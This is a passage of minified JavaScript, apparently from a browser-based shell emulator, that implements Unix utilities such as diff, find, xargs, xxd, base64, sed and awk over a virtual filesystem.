`).replace(/\\t/g,"	").replace(/\\r/g,"\r").replace(/\\\\/g,"\\");let f=[...m],w=[];for(let g=0;g<f.length;g++)if(f[g+1]==="-"&&f[g+2]){for(let y=f[g].charCodeAt(0);y<=f[g+2].charCodeAt(0);y++)w.push(String.fromCharCode(y));g+=2}else w.push(f[g]);return w},s=n(o[0]),r=o[1]?n(o[1]):[],a=new Set(s),l=t.c||t.C,d=m=>a.has(m)!==!!l,c=new Map;r.length&&!l&&s.forEach((m,f)=>{c.has(m)||c.set(m,r[Math.min(f,r.length-1)])});let h="",p=null,u=t.s?r.length&&!t.d?new Set(r):r.length?new Set(r):null:null;for(let m of e.stdin??""){let f=m;if(t.d){if(d(m))continue}else r.length&&d(m)&&(f=l?r.at(-1):c.get(m));t.s&&f===p&&(u?u.has(f):d(f))||(h+=f,p=f)}e.out(h)};L.tee=e=>{let[t,o]=X(e,"a",{append:"a"}),n=e.stdin??"",s=0;for(let r of o)try{e.vfs.write(e.abs(r),n,e.who,{append:!!t.a}),e.sh.note("wrote",e.abs(r))}catch(a){e.err(`tee: ${r}: ${a.message}
`),s=1}return e.out(n),s};L.column=e=>{let[t,o]=X(e,"ts:",{table:"t"}),s=e.input(o).flatMap(a=>we(a.text)).filter(Boolean).map(a=>t.s?a.split(t.s):a.trim().split(/\s+/));if(!t.t){e.out(s.map(a=>a.join(" ")+`
`).join(""));return}let r=[];s.forEach(a=>a.forEach((l,d)=>{r[d]=Math.max(r[d]??0,l.length)})),e.out(s.map(a=>a.map((l,d)=>d===a.length-1?l:l.padEnd(r[d]+2)).join("")+`
`).join(""))};L.comm=e=>{let[t,o]=X(e,"123"),[n,s]=e.input(o).map(c=>we(c.text));if(!s)return 1;let r=0,a=0,l=t[1]?"":"	",d=l+(t[2]?"":"	");for(;r<n.length||a<s.length;)a>=s.length||r<n.length&&n[r]<s[a]?(t[1]||e.out(n[r]+`
`),r++):r>=n.length||s[a]<n[r]?(t[2]||e.out(l+s[a]+`
`),a++):(t[3]||e.out(d+n[r]+`
`),r++,a++)};function Os(e,t){let o=e.length,n=t.length,s=Array.from({length:o+1},()=>new Uint16Array(n+1));for(let d=o-1;d>=0;d--)for(let c=n-1;c>=0;c--)s[d][c]=e[d]===t[c]?s[d+1][c+1]+1:Math.max(s[d+1][c],s[d][c+1]);let r=[],a=0,l=0;for(;a<o||l<n;)a<o&&l<n&&e[a]===t[l]?r.push([" ",a++,l++]):a<o&&(l>=n||s[a+1][l]>=s[a][l+1])?r.push(["-",a++,l]):r.push(["+",a,l++]);return r}L.diff=e=>{let[t,o]=X(e,"uyqrisw",{unified:"u",brief:"q",color:"color","color:":"color"},{code:2});if(o.length<2)throw new Q(`diff: missing operand after '${o[0]??"diff"}'
diff: Try 'diff --help' for more information.`,2);let n=e.input(o);if(n.bad||n.length<2)return 2;let[s,r]=n.map(f=>we(f.text)),a=f=>t.i?f.toLowerCase():t.w?f.replace(/\s+/g,""):f;if(s.map(a).join(`
`)===r.map(a).join(`
`))return t.s&&e.out(`Files ${o[0]} and ${o[1]} are identical
`),0;if(t.q)return e.out(`Files ${o[0]} and ${o[1]} differ
`),1;let l=Os(s.map(a),r.map(a)),d=e.tty,c=f=>d?"\x1B[31m"+f+le.r:f,h=f=>d?le.grn+f+le.r:f,p=f=>d?le.cyn+f+le.r:f;if(t.y)return e.out(l.map(([f,w,g])=>(f==="+"?"".padEnd(34)+"> "+r[g]:s[w].slice(0,32).padEnd(34)+(f==="-"?"<":"  "+r[g]))+`
`).join("")),1;if(t.u){e.out(`--- ${o[0]}	${me("%F %T",e.vfs.tryGet(e.abs(o[0]))?.m??0)}
+++ ${o[1]}	${me("%F %T",e.vfs.tryGet(e.abs(o[1]))?.m??0)}
`);let f=0;for(;f<l.length;){for(;f<l.length&&l[f][0]===" ";)f++;if(f>=l.length)break;let w=Math.max(0,f-3),g=f,y=0;for(;g<l.length&&y<=6;)y=l[g][0]===" "?y+1:0,g++;g=Math.min(l.length,g-Math.max(0,y-3));let b=l.slice(w,g);e.out(p(`@@ -${b[0][1]+1},${b.filter(C=>C[0]!=="+").length} +${b[0][2]+1},${b.filter(C=>C[0]!=="-").length} @@`)+`
`+b.map(([C,H,A])=>(C==="-"?c("-"+s[H]):C==="+"?h("+"+r[A]):" "+s[H])+`
`).join("")),f=g}return 1}let u=0,m=(f,w)=>w>1?`${f},${f+w-1}`:`${f}`;for(;u<l.length;){if(l[u][0]===" "){u++;continue}let f=u;for(;f<l.length&&l[f][0]!==" ";)f++;let w=l.slice(u,f),g=w.filter(H=>H[0]==="-"),y=w.filter(H=>H[0]==="+"),b=w[0][1],C=w[0][2];e.out(p(g.length&&y.length?`${m(b+1,g.length)}c${m(y[0][2]+1,y.length)}`:g.length?`${m(b+1,g.length)}d${C}`:`${b}a${m(C+1,y.length)}`)+`
`+g.map(H=>c("< "+s[H[1]])+`
`).join("")+(g.length&&y.length?`---
`:"")+y.map(H=>h("> "+r[H[2]])+`
`).join("")),u=f}return 1};L.cmp=e=>{let t=e.input(e.args.filter(s=>s[0]!=="-"));if(t.length<2)return 2;let[o,n]=t.map(s=>s.text);for(let s=0;s<Math.max(o.length,n.length);s++)if(o[s]!==n[s])return s>=o.length||s>=n.length?e.err(`cmp: EOF on ${s>=o.length?t[0].name:t[1].name} after byte ${s}
`):e.out(`${t[0].name} ${t[1].name} differ: byte ${s+1}, line ${o.slice(0,s).split(`
`).length}
`),1};L.find=async e=>{let t=[...e.args],o=[];for(;t.length&&!/^[-(!]/.test(t[0]);)o.push(t.shift());o.length||o.push(".");let n=1/0,s=0,r=0,a=!1,l=[],d=(b,C)=>b[0]==="+"?C>+b.slice(1):b[0]==="-"?C<+b.slice(1):C===+b,c=e.sh.now(),h=0,p=b=>{if(h>=t.length)throw new Q(`find: missing argument to \`${b}'`);return t[h++]},u={"-name":b=>{let C=Ve(p(b));return H=>C.test(H.name)},"-iname":b=>{let C=new RegExp(Ve(p(b)).source,"is");return H=>C.test(H.name)},"-path":b=>{let C=Ve(p(b));return H=>C.test(H.label)},"-regex":b=>{let C=new RegExp("^(?:"+Ct(p(b)).source+")$");return H=>C.test(H.label)},"-type":b=>{let C=p(b);if(!/^[fdl]$/.test(C))throw new Q(`find: Unknown argument to -type: ${C}`);return H=>H.node.t===C},"-size":b=>{let C=p(b),H=/^([+-]?)(\d+)([cwbkMG]?)$/.exec(C);if(!H)throw new Q(`find: Invalid argument \`${C}' to -size`);let A={c:1,w:2,b:512,"":512,k:1024,M:1048576,G:1073741824}[H[3]];return P=>d(H[1]+H[2],Math.ceil(e.vfs.size(P.node)/A))},"-mtime":b=>{let C=p(b);return H=>d(C,Math.floor((c-H.node.m)/864e5))},"-mmin":b=>{let C=p(b);return H=>d(C,Math.floor((c-H.node.m)/6e4))},"-newer":b=>{let C=e.vfs.get(e.abs(p(b))).m;return H=>H.node.m>C},"-user":b=>{let C=p(b);if(!e.sh.users[C])throw new Q(`find: '${C}' is not the name of a known user`);return H=>H.node.u===C},"-group":b=>{let C=p(b);return H=>H.node.g===C},"-perm":b=>{let C=p(b),H=/^([-/]?)([0-7]{1,4})$/.exec(C),A,P;if(H)A=parseInt(H[2],8),P=H[1];else{let _=/^([-/]?)(.+)$/.exec(C);if(P=_[1],A=/u[+=]s/.test(_[2])?2048:/g[+=]s/.test(_[2])?1024:/o[+=]w/.test(_[2])?2:NaN,Number.isNaN(A))throw new Q(`find: invalid mode '${C}'`)}return _=>_.node.t!=="l"&&(P==="-"?(_.node.mode&A)===A:P==="/"?!A||(_.node.mode&A)!==0:_.node.mode===A)},"-empty":()=>b=>b.node.t==="d"?!b.node.c.size:b.node.t==="f"&&!e.vfs.size(b.node),"-readable":()=>b=>e.vfs.can(b.node,"r",e.who),"-writable":()=>b=>e.vfs.can(b.node,"w",e.who),"-executable":()=>b=>e.vfs.can(b.node,"x",e.who),"-maxdepth":b=>(n=+p(b),()=>!0),"-mindepth":b=>(s=+p(b),()=>!0),"-print":()=>(a=!0,b=>(e.out(b.label+`
`),!0)),"-print0":()=>(a=!0,b=>(e.out(b.label+"\0"),!0)),"-ls":()=>(a=!0,b=>(e.out(`${String(b.node.ino).padStart(9)} ${String(Math.ceil(e.vfs.size(b.node)/4096)*4).padStart(6)} ${Ce(b.node)} ${String(b.node.links??2).padStart(3)} ${b.node.u.padEnd(8)} ${b.node.g.padEnd(8)} ${String(e.vfs.size(b.node)).padStart(8)} ${Kt(b.node.m,c)} ${b.label}
`),!0)),"-delete":()=>(a=!0,b=>(b.del=!0,!0)),"-prune":()=>b=>(b.prune=!0,!0),"-printf":b=>{a=!0;let C=p(b);return H=>(e.out(C.replace(/\\n/g,`
`).replace(/\\t/g,"	").replace(/%(.)/g,(A,P)=>({p:H.label,f:H.name,s:e.vfs.size(H.node),u:H.node.u,g:H.node.g,m:St(H.node),M:Ce(H.node)})[P]??"%"+P)),!0)}},m=b=>C=>{a=!0;let H=[];for(;h<t.length&&t[h]!==";"&&t[h]!=="+";)H.push(t[h++]);if(h>=t.length)throw new Q(`find: missing argument to \`${C}'`);if(t[h++]==="+"){let P=[];return l.push([H,P]),_=>(P.push(_.label),!0)}return async P=>{let _=H.map(G=>G.replaceAll("{}",P.label));return b&&!/^y/i.test(await e.term.ask(`< ${_[0]} ... ${P.label} > ? `))?!1:await e.sh.invoke(_,{...e.io,in:e.io.in??""})===0}};u["-exec"]=m(!1),u["-ok"]=m(!0);let f=()=>{let b=w();for(;t[h]==="-o"||t[h]==="-or";){h++;let C=w(),H=b;b=async A=>await H(A)||await C(A)}return b},w=()=>{let b=null;for(;h<t.length&&t[h]!=="-o"&&t[h]!=="-or"&&t[h]!==")";){if(t[h]==="-a"||t[h]==="-and"){h++;continue}let C=g(),H=b;b=H?async A=>await H(A)&&await C(A):C}return b??(()=>!0)},g=()=>{if(t[h]==="!"||t[h]==="-not"){h++;let C=g();return async H=>!await C(H)}if(t[h]==="("){h++;let C=f();if(t[h]!==")")throw new Q("find: invalid expression; expected to find a ')' but didn't see one.");return h++,C}let b=t[h++];if(!u[b])throw new Q(b[0]==="-"?`find: unknown predicate \`${b}'`:`find: paths must precede expression: \`${b}'
find: possible unquoted pattern after predicate \`-name'?`);return u[b](b)},y=t.length?f():()=>!0;e.sh.note("find",e.args);for(let b of o){let C=e.abs(b);if(!e.vfs.tryGet(C,{who:e.who,follow:!1})){e.err(`find: '${b}': No such file or directory
`),r=1;continue}let H=j=>j===C?b:b.replace(/\/$/,"")+"/"+j.slice(C==="/"?1:C.length+1),A=[],P=[],_=[...e.vfs.descend(C,e.who,0,j=>{!P.some(O=>j.startsWith(O))&&j.split("/").length-C.split("/").length<=n&&(e.err(`find: '${H(j)}': Permission denied
`),r=1)})],G=0;for(let j of _){if(++G%400===0&&await e.wait(0),j.depth>n||P.some(S=>j.path.startsWith(S+"/"))||(j.label=H(j.path),j.name=j.path===C?de(b.replace(/\/+$/,"")||"/"):de(j.path),j.depth<s))continue;let O=await y(j);j.prune&&P.push(j.path),O&&!a&&e.out(j.label+`
`),j.del&&A.push(j)}for(let j of A.reverse())try{j.node.t==="d"?e.vfs.rmdir(j.path,e.who):e.vfs.remove(j.path,e.who)}catch(O){e.err(`find: cannot delete '${j.label}': ${O.message}
`),r=1}}for(let[b,C]of l)C.length&&await e.sh.invoke(b.flatMap(H=>H==="{}"?C:[H]),{...e.io,in:e.io.in??""});return r};L.locate=e=>{let[t,o]=X(e,"icl:b");if(!o.length)return 1;let n=/[*?[]/.test(o[0])?Ve(o[0]):null,s=[];for(let r of e.vfs.descend("/",null)){let a=t.b?de(r.path):r.path;/^\/(tmp|proc)\//.test(r.path)||(n?n.test(a):t.i?a.toLowerCase().includes(o[0].toLowerCase()):a.includes(o[0]))&&s.push(r.path)}return t.c?e.out(s.length+`
`):e.out(s.slice(0,t.l?+t.l:void 0).map(r=>r+`
`).join("")),+!s.length};L.updatedb=e=>{if(e.who.name!=="root")return e.err("updatedb: can not open a temporary file for `/var/lib/plocate/plocate.db'\n"),1};L.xargs=async e=>{let[t,o]=X(e,"n:I:0tr",{null:"0"},{stopAtFirst:!0}),n=t[0]?(e.stdin??"").split("\0").filter(Boolean):t.I?we(e.stdin??"").map(l=>l.trim()).filter(Boolean):(e.stdin??"").match(/"[^"]*"|'[^']*'|\S+/g)?.map(l=>l.replace(/^(["'])(.*)\1$/,"$2"))??[],s=o.length?o:["echo"];if(!n.length&&t.r)return 0;let r=0,a=async l=>{t.t&&e.err(l.join(" ")+`
`),await e.sh.invoke(l,{...e.io,in:""})&&(r=123)};if(t.I)for(let l of n)await a(s.map(d=>d.replaceAll(t.I,l)));else{let l=t.n?+t.n:1/0;for(let d=0;d<Math.max(1,n.length)&&(await a([...s,...n.slice(d,d+l)]),l!==1/0);d+=l);}return r};L.strings=e=>{let[t,o]=X(e,"n:a"),n=+(t.n??4),s=e.input(o);for(let{text:r}of s)e.out((r.match(new RegExp(`[\\x20-\\x7e\\t]{${n},}`,"g"))??[]).map(a=>a+`
`).join(""));return s.bad};function Ns(e,{cols:t=16,group:o=2,start:n=0}={}){let s="";for(let r=0;r<e.length;r+=t){let a=e.slice(r,r+t),l="";for(let d=0;d<t;d++)l+=d<a.length?a[d].toString(16).padStart(2,"0"):"  ",d%o===o-1&&(l+=" ");s+=`${(n+r).toString(16).padStart(8,"0")}: ${l} ${[...a].map(d=>d>31&&d<127?String.fromCharCode(d):".").join("")}
`}return s}var Dt=(e,t)=>{if(!t.length)return new TextEncoder().encode(e.stdin??"");let o=e.vfs.get(e.abs(t[0]),{who:e.who});return e.vfs.read(e.abs(t[0]),e.who),e.sh.note("read",e.abs(t[0])),Ye(o.dyn?{data:o.dyn()}:o)};L.xxd=e=>{let[t,o]=X(e,"l:s:pc:g:"),n=Dt(e,o),s=+(t.s??0);n=n.slice(s,t.l?s+ +t.l:void 0),t.p?e.out([...n].map(r=>r.toString(16).padStart(2,"0")).join("").replace(/.{60}/g,`$&
`)+`
`):e.out(Ns(n,{cols:+(t.c??16),group:+(t.g??2),start:s}))};L.hexdump=e=>{let[t,o]=X(e,"Cn:"),n=Dt(e,o);t.n&&(n=n.slice(0,+t.n));let s="";for(let r=0;r<n.length;r+=16){let a=[...n.slice(r,r+16)],l=a.map(d=>d.toString(16).padStart(2,"0"));s+=r.toString(16).padStart(8,"0")+"  "+l.slice(0,8).join(" ").padEnd(23)+"  "+l.slice(8).join(" ").padEnd(23)+`  |${a.map(d=>d>31&&d<127?String.fromCharCode(d):".").join("")}|
`}e.out(s+n.length.toString(16).padStart(8,"0")+`
`)};L.base64=e=>{let[t,o]=X(e,"dw:",{decode:"d"});if(t.d)try{let n=atob((o.length?e.vfs.read(e.abs(o[0]),e.who):e.stdin??"").replace(/\s/g,""));e.out(new TextDecoder().decode(Uint8Array.from(n,s=>s.charCodeAt(0))))}catch{return e.err(`base64: invalid input
`),1}else{let n=Dt(e,o),s="";for(let a of n)s+=String.fromCharCode(a);let r=+(t.w??76);s=btoa(s),e.out((r?s.replace(new RegExp(`.{${r}}(?!$)`,"g"),`$&
`):s)+`
`)}};var yn=e=>[...e].map(t=>t.toString(16).padStart(2,"0")).join(""),xo=e=>async t=>{let[o,n]=X(t,"cb",{check:"c"});if(o.c){let r=0;for(let a of we(t.input(n)[0]?.text??"")){let l=/^([0-9a-f]+)\s+\*?(.+)$/.exec(a);if(!l)continue;let d=!1;try{d=await e(Dt(t,[l[2]]))===l[1]}catch{t.err(`${t.name}: ${l[2]}: No such file or directory
`)}t.out(`${l[2]}: ${d?"OK":"FAILED"}
`),d||r++}return r?(t.err(`${t.name}: WARNING: ${r} computed checksum did NOT match
`),1):0}let s=0;for(let r of n.length?n:["-"])try{t.out(`${await e(Dt(t,r==="-"?[]:[r]))}  ${r}
`)}catch(a){if(!(a instanceof ne))throw a;t.err(`${t.name}: ${r}: ${a.message}
`),s=1}return s};L.md5sum=xo(async e=>mn(e));L.sha256sum=xo(async e=>yn(new Uint8Array(await crypto.subtle.digest("SHA-256",e))));L.sha1sum=xo(async e=>yn(new Uint8Array(await crypto.subtle.digest("SHA-1",e))));function gn(e,t,{ext:o,quiet:n,name:s="sed"}={}){let r=m=>new Q(`sed: -e expression #1, char ${Math.min(a+1,e.length)}: ${m}`),a=0,l=[],d=()=>{let m,f=e.slice(a);if(m=/^\d+/.exec(f))return a+=m[0].length,{n:+m[0]};if(f[0]==="$")return a++,{last:!0};if(f[0]==="/"){let w=1;for(;w<f.length&&f[w]!=="/";)f[w]==="\\"&&w++,w++;if(w>=f.length)throw r("unterminated address regex");a+=w+1;let g=!1;return e[a]==="I"&&(g=!0,a++),{re:Ct(f.slice(1,w),{ext:o,i:g})}}return null};for(;a<e.length;){for(;/[\s;]/.test(e[a]??"");)a++;if(a>=e.length)break;if(e[a]==="}"){a++;let f=l.findLast(w=>w.k==="{"&&w.end===void 0);if(!f)throw r("unexpected `}'");f.end=l.length;continue}let m={a:d()};if(m.a&&e[a]===","&&(a++,m.b=d(),!m.b))throw r("unexpected `,'");for(;e[a]===" ";)a++;if(e[a]==="!"&&(m.not=!0,a++),m.k=e[a++],!m.k)throw r("missing command");if(m.k==="s"||m.k==="y"){let f=e[a++],w=()=>{let b="";for(;a<e.length&&e[a]!==f;){if(e[a]==="\\"){if(e[a+1]===f){b+=f,a+=2;continue}b+=e[a++]}b+=e[a++]}if(a>=e.length)throw r(`unterminated \`${m.k}' command`);return a++,b},g=w(),y=w();if(m.k==="y")m.map=Object.fromEntries([...g].map((b,C)=>[b,y[C]]));else{let b=/^[gpiI0-9]*/.exec(e.slice(a))[0];if(a+=b.length,e[a]&&!/[\s;}]/.test(e[a]))throw r("unknown option to `s'");m.re=Ct(g,{ext:o,i:/i/i.test(b),flags:"g"}),m.g=b.includes("g"),m.nth=+(/\d+/.exec(b)?.[0]??1),m.p=b.includes("p"),m.to=y}}else if("aic".includes(m.k)){let f=e.indexOf(`
`,a);f<0&&(f=e.length),m.t=e.slice(a,f).replace(/^\\?\s*/,""),a=f}else if(!"dpq={".includes(m.k))throw r(`unknown command: \`${m.k}'`);l.push(m)}let c=(m,f)=>{let w="",g="";for(let y=0;y<m.length;y++){let b=m[y];if(b==="&")b=f[0];else if(b==="\\"){let C=m[++y];if(/\d/.test(C))b=f[+C]??"";else if(C==="n")b=`
`;else if(C==="t")b="	";else if("ULE".includes(C)){g=C==="E"?"":C;continue}else b=C??""}w+=g==="U"?b.toUpperCase():g==="L"?b.toLowerCase():b}return w},h="",p=new Map,u=(m,f,w)=>m.n?m.n===f:m.last?f===t.length:m.re.test(w);e:for(let m=1;m<=t.length;m++){let f=t[m-1],w="";for(let g=0;g<l.length;g++){let y=l[g],b=!0;if(y.b?p.get(y)?(u(y.b,m,f)||y.b.n&&m>=y.b.n)&&p.set(y,!1):(b=u(y.a,m,f),b&&!(y.b.n&&y.b.n<=m)&&p.set(y,!0)):y.a&&(b=u(y.a,m,f)),b===!!y.not){y.k==="{"&&(g=(y.end??l.length)-1);continue}if(y.k==="s"){let C=0,H=!1;f=f.replace(y.re,(...A)=>(C++,(y.g?C>=y.nth:C===y.nth)?(H=!0,c(y.to,A)):A[0])),H&&y.p&&(h+=f+`
`)}else if(y.k==="y")f=[...f].map(C=>y.map[C]??C).join("");else{if(y.k==="d")continue e;if(y.k==="p")h+=f+`
`;else if(y.k==="=")h+=m+`
`;else if(y.k==="i")h+=y.t+`
`;else if(y.k==="a")w+=y.t+`
`;else if(y.k==="c"){h+=y.t+`
`;continue e}else if(y.k==="q")return n||(h+=f+`
`),h+w}}n||(h+=f+`
`),h+=w}return h}L.sed=e=>{let[t,o]=X(e,"nEre:i",{quiet:"n","regexp-extended":"E","in-place":"i","expression:":"e"}),n=e.args.flatMap((l,d)=>l==="-e"?[e.args[d+1]]:[]),s=t.e!==void 0?n.length?n.join(`
`):t.e:o.shift();if(s===void 0)throw new Q("Usage: sed [OPTION]... {script-only-if-no-other-script} [input-file]...");let r={ext:t.E||t.r,quiet:t.n},a=e.input(o);if(t.i)for(let l of a)l.path&&e.vfs.write(l.path,gn(s,we(l.text),r),e.who);else e.out(gn(s,a.flatMap(l=>we(l.text)),r));return a.bad?2:0};function Ws(e){let t=[],o=0,n=/\s*(?:(#[^\n]*)|(\n|;)|("(?:\\.|[^"\\])*")|(\d+\.?\d*(?:e[+-]?\d+)?|\.\d+)|([A-Za-z_]\w*)|(\+\+|--|\+=|-=|\*=|\/=|%=|==|!=|<=|>=|&&|\|\||!~|>>|[-+*/%^<>=!~?:,(){}[\]$|]))/y,s=(S="syntax error")=>new Q(`awk: cmd. line:1: ${e}
awk: cmd. line:1: ${" ".repeat(Math.min(o,60))}^ ${S}`,2),r=()=>{let S=t.at(-1);return S&&(S.t==="num"||S.t==="name"||S.t==="str"||S.v===")"||S.v==="]"||S.v==="$")};for(;o<e.length;){let S=/\s*/y;S.lastIndex=o;let R=S.exec(e)[0];if(R.includes(`
`)&&t.push({t:"nl",v:";"}),o+=R.length,o>=e.length)break;if(e[o]==="/"&&!r()){let I=o+1;for(;I<e.length&&e[I]!=="/";)e[I]==="\\"&&I++,I++;if(I>=e.length)throw s("unterminated regexp");t.push({t:"re",v:Ct(e.slice(o+1,I),{ext:!0})}),o=I+1;continue}n.lastIndex=o;let k=n.exec(e);if(!k)throw s();o=n.lastIndex,!k[1]&&(k[2]?t.push({t:"nl",v:";"}):k[3]?t.push({t:"str",v:k[3].slice(1,-1).replace(/\\(.)/g,(I,q)=>({n:`
`,t:"	",'"':'"',"\\":"\\","/":"/"})[q]??"\\"+q)}):k[4]?t.push({t:"num",v:+k[4]}):k[5]?t.push({t:"name",v:k[5]}):t.push({t:"op",v:k[6]}))}let a=0,l=S=>t[a]&&t[a].t!=="str"&&t[a].v===S,d=S=>{if(!l(S))throw s();a++},c=()=>{for(;t[a]?.t==="nl";)a++},h=()=>{let S=t[a++];if(!S)throw s("unexpected end");if(S.t==="num")return["n",S.v];if(S.t==="str")return["s",S.v];if(S.t==="re")return["re",S.v];if(S.v==="("){let R=_();if(l(",")){let v=[R];for(;l(",");)a++,v.push(_());return d(")"),["grp",v]}return d(")"),["par",R]}if(S.v==="$")return["$",l("++")||l("-")?m():h()];if(S.v==="-")return["neg",m()];if(S.v==="!")return["not",m()];if(S.v==="+")return["par",m()];if(S.v==="++"||S.v==="--")return["pre",S.v,h()];if(S.t==="name"){if(l("(")&&qs.has(S.v)){a++;let R=[];for(;!l(")");)R.push(_()),l(",")&&a++;return a++,["fn",S.v,R]}if(S.v==="length")return["fn","length",[]];if(l("[")){a++;let R=[_()];for(;l(",");)a++,R.push(_());return d("]"),["ix",S.v,R]}return["v",S.v]}throw s()},p=()=>{let S=h();return l("++")||l("--")?["post",t[a++].v,S]:S},u=()=>{let S=p();return l("^")?(a++,["b","^",S,m()]):S},m=()=>u(),f=(S,R)=>()=>{let v=S();for(;t[a]?.t==="op"&&R.includes(t[a].v);)v=["b",t[a++].v,v,S()];return v},w=f(m,["*","/","%"]),g=f(w,["+","-"]),y=()=>{let S=g();for(;t[a]&&(t[a].t==="str"||t[a].t==="num"||t[a].t==="name"&&t[a].v!=="in"||["$","(","!"].includes(t[a].t==="op"?t[a].v:""));)S=["cat",S,g()];return S},b=!1,H=f(()=>{let S=y();for(;t[a]?.t==="op"&&["<",">","<=",">=","==","!=","~","!~"].includes(t[a].v)&&!(b&&t[a].v===">");)S=["b",t[a++].v,S,y()];return l("in")&&t[a].t==="name"&&(a++,S=["in",S,t[a++].v]),S},["&&"]),A=f(H,["||"]),P=()=>{let S=A();if(l("?")){a++;let R=_();return d(":"),["?",S,R,_()]}return S},_=()=>{let S=P();return t[a]?.t==="op"&&["=","+=","-=","*=","/=","%="].includes(t[a].v)?["set",t[a++].v,S,_()]:S},G=()=>{if(c(),l("{"))return j();let S=t[a];if(S?.t==="name"){if(S.v==="print"||S.v==="printf"){a++;let R=[];for(b=!0;t[a]&&t[a].t!=="nl"&&!l("}")&&!l(">")&&!l(">>")&&!l("|");)R.push(_()),l(",")&&a++;b=!1;let v=null;return(l(">")||l(">>"))&&(v=[t[a++].v,y()]),[S.v,R.length===1&&R[0][0]==="grp"?R[0][1]:R,v]}if(S.v==="if"){a++,d("(");let R=_();d(")");let v=G(),k=a;return c(),l("else")?(a++,["if",R,v,G()]):(a=k,["if",R,v])}if(S.v==="while"){a++,d("(");let R=_();return d(")"),["for",null,R,null,G()]}if(S.v==="for"){if(a++,d("("),t[a]?.t==="name"&&t[a+1]?.v==="in"){let I=t[a].v,q=t[a+2].v;return a+=3,d(")"),["forin",I,q,G()]}let R=t[a].t==="nl"?null:_();a++;let v=t[a].t==="nl"?null:_();a++;let k=l(")")?null:_();return d(")"),["for",R,v,k,G()]}if(S.v==="next"||S.v==="exit"||S.v==="break"||S.v==="continue")return a++,[S.v];if(S.v==="delete")return a++,["del",h()]}return["e",_()]},j=()=>{d("{");let S=[];for(c();!l("}");){if(a>=t.length)throw s("unexpected end of program");S.push(G()),c()}return a++,["blk",S]},O=[];for(c();a<t.length;){let S=null;l("BEGIN")||l("END")?S=[t[a++].v]:l("{")||(S=_(),l(",")&&(a++,S=["rng",S,_(),{on:!1}]));let R=l("{")?j():null;O.push([S,R]),c()}return O}var qs=new Set(["length","substr","index","split","sub","gsub","match","toupper","tolower","sprintf","int","sqrt","rand","srand","log","exp","strftime","systime"]);function Fs(e,t,{fs:o=" ",vars:n={},printf:s,out:r,now:a}){let l=Ws(e),d={FS:o,OFS:" ",ORS:`
`,NR:0,NF:0,FNR:0,RS:`
`,FILENAME:"",...n},c={},h=[""],p=0,u=v=>typeof v=="number"?v:ko(String(v??"")),m=v=>typeof v=="number"?Number.isInteger(v)?String(v):String(+v.toPrecision(6)):v??"",f=v=>typeof v=="number"||v instanceof w&&/^\s*[-+]?\d*\.?\d+\s*$/.test(v.s);class w{constructor(k){this.s=k}toString(){return this.s}}let g=v=>v instanceof w?v.s:v,y=v=>v instanceof w?f(v)?u(v.s)!==0:v.s!=="":typeof v=="number"?v!==0:!!v,b=v=>{let k=d.FS,I=k===" "?v.trim().split(/\s+/).filter(Boolean):v===""?[]:k.length===1?v.split(k):v.split(new RegExp(k));h=[v,...I],d.NF=I.length},C=()=>{h[0]=h.slice(1,d.NF+1).map(v=>v??"").join(d.OFS)},H=(v,k)=>{if(v[0]==="v")d[v[1]]=k,v[1]==="NF"&&(h.length=k+1,C());else if(v[0]==="ix")(c[v[1]]??=new Map).set(v[2].map(I=>m(g(_(I)))).join(""),k);else if(v[0]==="$"){let I=u(g(_(v[1])));if(I===0)b(m(g(k)));else{for(;h.length<=I;)h.push("");h[I]=m(g(k)),d.NF=Math.max(d.NF,I),C()}}else throw new Q("awk: cmd. line:1: invalid assignment",2);return k},A={"+":(v,k)=>v+k,"-":(v,k)=>v-k,"*":(v,k)=>v*k,"/":(v,k)=>{if(!k)throw new Q("awk: cmd. line:1: fatal: division by zero attempted",2);return v/k},"%":(v,k)=>v%k,"^":(v,k)=>v**k},P=v=>v[0]==="re"?v[1]:Ct(m(g(_(v))),{ext:!0}),_=v=>{switch(v[0]){case"n":case"s":return v[1];case"par":return _(v[1]);case"re":return+v[1].test(h[0]);case"v":return d[v[1]]??"";case"$":{let k=u(g(_(v[1])));return new w(h[k]??"")}case"ix":{let k=c[v[1]]??=new Map,I=v[2].map(q=>m(g(_(q)))).join("");return k.has(I)||k.set(I,""),k.get(I)}case"neg":return-u(g(_(v[1])));case"not":return+!y(_(v[1]));case"cat":return m(g(_(v[1])))+m(g(_(v[2])));case"?":return y(_(v[1]))?_(v[2]):_(v[3]);case"in":return+!!c[v[2]]?.has(m(g(_(v[1]))));case"pre":return H(v[2],u(g(_(v[2])))+(v[1]==="++"?1:-1));case"post":{let k=u(g(_(v[2])));return H(v[2],k+(v[1]==="++"?1:-1)),k}case"set":return H(v[2],v[1]==="="?_(v[3]):A[v[1][0]](u(g(_(v[2]))),u(g(_(v[3])))));case"b":{let k=v[1];if(k==="&&")return+(y(_(v[2]))&&y(_(v[3])));if(k==="||")return+(y(_(v[2]))||y(_(v[3])));if(k==="~")return+P(v[3]).test(m(g(_(v[2]))));if(k==="!~")return+!P(v[3]).test(m(g(_(v[2]))));let I=_(v[2]),q=_(v[3]);if(A[k])return A[k](u(g(I)),u(g(q)));let M=(f(I)||I==="")&&(f(q)||q==="")&&(typeof I=="number"||typeof q=="number"||f(I)&&f(q)),$=M?u(g(I)):m(g(I)),E=M?u(g(q)):m(g(q));return+{"<":$<E,">":$>E,"<=":$<=E,">=":$>=E,"==":$===E,"!=":$!==E}[k]}case"grp":return v[1].map(k=>m(g(_(k)))).join("");case"fn":{let k=v[2],I=M=>m(g(_(k[M]))),q=M=>u(g(_(k[M])));switch(v[1]){case"length":return k.length?k[0][0]==="v"&&c[k[0][1]]?c[k[0][1]].size:I(0).length:h[0].length;case"substr":{let M=q(1),$=I(0);return k[2]?$.slice(Math.max(0,M-1),Math.max(0,M-1+q(2))):$.slice(Math.max(0,M-1))}case"index":return I(0).indexOf(I(1))+1;case"toupper":return I(0).toUpperCase();case"tolower":return I(0).toLowerCase();case"int":return Math.trunc(q(0));case"sqrt":return Math.sqrt(q(0));case"log":return Math.log(q(0));case"exp":return Math.exp(q(0));case"rand":return Math.random();case"srand":return 0;case"systime":return Math.floor(a()/1e3);case"strftime":return me(k.length?I(0):"%c",k[1]?q(1)*1e3:a());case"sprintf":return s(I(0),k.slice(1).map(M=>m(g(_(M)))));case"split":{let M=I(0),$=k[2]?I(2):d.FS,E=$===" "?M.trim().split(/\s+/).filter(Boolean):M.split($.length===1?$:new RegExp($));return c[k[1][1]]=new Map(E.map((W,z)=>[String(z+1),new w(W)])),E.length}case"match":{let M=P(k[1]).exec(I(0));return 